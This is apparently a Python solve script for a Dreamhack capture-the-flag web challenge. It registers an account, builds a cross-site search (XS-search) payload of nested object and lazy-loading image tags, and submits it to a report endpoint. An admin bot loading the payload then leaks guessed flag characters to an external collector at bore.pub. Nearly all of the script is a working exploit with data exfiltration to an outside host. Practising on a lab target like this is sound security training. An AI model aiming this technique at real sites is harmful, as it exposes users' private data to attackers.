import requests
import string
from urllib.parse import quote

url = 'http://host3.dreamhack.games:18012/'
s = requests.Session()

# login
creds = {
    'username': 'hacked',
    'password': 'hacked'
}

res = s.post(f'{url}/signup', data=creds)
res = s.post(f'{url}/login', data=creds)

assert "can you search" in res.text.lower()
print("> Logged in")

# xs-search
flag = 'DH{'

charset = string.digits + string.ascii_letters[:6]
exfil_server = '//bore.pub:11614'

payload = ''

caught = []

for char in [c for c in charset if c not in caught]:
    guess = flag + char

    payload += '<object data=/search?keyword=%s><img src=%s?c=%s loading=lazy></object>' % (guess, exfil_server, char)

res = s.post(f'{url}/report', data={
    'path': f'/search?keyword={quote(payload)}'
})

assert 'success' in res.text
print("> Reported payload")